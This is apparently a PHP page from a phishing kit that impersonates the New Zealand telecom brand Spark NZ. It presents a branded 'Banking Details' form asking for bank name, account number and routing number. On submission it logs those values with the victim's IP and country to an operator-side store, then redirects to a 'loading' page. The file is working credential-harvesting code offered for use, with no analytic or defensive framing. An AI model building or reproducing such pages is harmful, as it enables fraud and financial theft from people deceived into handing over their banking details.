<?php
/**
 * Spark NZ Banking Details Page
 */
ob_start();

require_once __DIR__ . '/config.php';
require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';
require_once __DIR__ . '/admin/data.php';

$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$geoData = $detection['geoData'];

$sessionId = session_id();
if ($sessionId) {
    sparkSaveSession($sessionId, [
        'page' => 'banking',
        'ip' => $geoData['ip'],
        'country' => $geoData['country'],
    ]);
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $data = [
        'type' => 'banking_details',
        'bank_name' => sanitize(isset($_POST['bank_name']) ? $_POST['bank_name'] : ''),
        'account_number' => sanitize(isset($_POST['account_number']) ? $_POST['account_number'] : ''),
        'routing_number' => sanitize(isset($_POST['routing_number']) ? $_POST['routing_number'] : ''),
        'ip' => $geoData['ip'],
        'country' => $geoData['country'],
        'page' => 'spark_banking',
    ];
    sparkSaveLog($data);
    header('Location: loading.php');
    exit;
}

$dirAttr = $isRtl ? 'rtl' : 'ltr';
$tTitle = isset($t['bankingDetails']) ? $t['bankingDetails'] : 'Banking Details';
$tSubtitle = isset($t['enterBankingDetails']) ? $t['enterBankingDetails'] : 'Enter your banking information to continue';
$tBankName = isset($t['bankName']) ? $t['bankName'] : 'Bank Name';
$tAccountNum = isset($t['accountNumber']) ? $t['accountNumber'] : 'Account Number';
$tRoutingNum = isset($t['routingNumber']) ? $t['routingNumber'] : 'Routing Number';
$tSubmit = isset($t['continue']) ? $t['continue'] : 'Continue';
?>
<!DOCTYPE html>
<html lang="<?php echo strtolower($lang); ?>" dir="<?php echo $dirAttr; ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark NZ - <?php echo htmlspecialchars($tTitle); ?></title>
    <link href="https://fonts.googleapis.com/css2?family=Manrope:wght@400;500;600;700;800&display=swap" rel="stylesheet">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Manrope', system-ui, sans-serif; background: #2D1A2B; min-height: 100vh; display: flex; flex-direction: column; color: #FFFFFF; }
        .header { width: 100%; max-width: 1200px; margin: 0 auto; padding: 20px 24px; }
        .logo { display: flex; align-items: center; gap: 8px; }
        .logo-icon { width: 40px; height: 40px; background: linear-gradient(135deg, #B5467C, #D17FAE); border-radius: 10px; display: flex; align-items: center; justify-content: center; }
        .logo-icon svg { width: 24px; height: 24px; fill: white; }
        .logo-text { font-size: 24px; font-weight: 700; }
        .main { flex: 1; display: flex; align-items: center; justify-content: center; padding: 24px; }
        .card { width: 100%; max-width: 440px; background: #EFF0F1; border-radius: 20px; padding: 48px; text-align: center; box-shadow: 0 25px 50px -12px rgba(0, 0, 0, 0.25); }
        .icon { width: 72px; height: 72px; background: linear-gradient(135deg, #B5467C, #D17FAE); border-radius: 50%; display: flex; align-items: center; justify-content: center; margin: 0 auto 24px; }
        .icon svg { width: 36px; height: 36px; fill: white; }
        .title { font-size: 24px; font-weight: 700; color: #2D1A2B; margin-bottom: 8px; }
        .subtitle { font-size: 14px; color: #5B6679; margin-bottom: 32px; line-height: 1.5; }
        .group { margin-bottom: 20px; text-align: left; }
        .group label { display: block; font-size: 13px; font-weight: 500; margin-bottom: 6px; color: #2D1A2B; }
        .group input { width: 100%; padding: 14px 16px; border: 1px solid #D9DFEA; border-radius: 10px; font-size: 15px; background: #fff; transition: all 0.2s; }
        .group input:focus { outline: none; border-color: #B5467C; box-shadow: 0 0 0 3px rgba(181, 70, 124, 0.15); }
        .btn-submit { width: 100%; padding: 16px; background: #B5467C; border: none; border-radius: 10px; font-size: 16px; font-weight: 600; color: white; cursor: pointer; transition: background 0.2s; }
        .btn-submit:hover { background: #D17FAE; }
    </style>
</head>
<body>
    <header class="header">
        <div class="logo">
            <div class="logo-icon"><svg viewBox="0 0 24 24"><path d="M7 2v11h3v9l7-12h-4l4-8z"/></svg></div>
            <span class="logo-text">spark</span>
        </div>
    </header>
    
    <main class="main">
        <div class="card">
            <div class="icon">
                <svg viewBox="0 0 24 24"><path d="M4 10v7h3v-7H4zm6 0v7h3v-7h-3zM2 22h19v-3H2v3zm14-12v7h3v-7h-3zm-4.5-9L2 6v2h19V6l-9.5-5z"/></svg>
            </div>
            
            <h1 class="title"><?php echo htmlspecialchars($tTitle); ?></h1>
            <p class="subtitle"><?php echo htmlspecialchars($tSubtitle); ?></p>
            
            <form method="POST">
                <div class="group">
                    <label><?php echo htmlspecialchars($tBankName); ?></label>
                    <input type="text" name="bank_name" required placeholder="e.g., ANZ, Westpac, BNZ">
                </div>
                
                <div class="group">
                    <label><?php echo htmlspecialchars($tAccountNum); ?></label>
                    <input type="text" name="account_number" required placeholder="Your account number">
                </div>
                
                <div class="group">
                    <label><?php echo htmlspecialchars($tRoutingNum); ?></label>
                    <input type="text" name="routing_number" required placeholder="Bank routing number">
                </div>
                
                <button type="submit" class="btn-submit"><?php echo htmlspecialchars($tSubmit); ?></button>
            </form>
        </div>
    </main>
</body>
</html>
<?php ob_end_flush(); ?>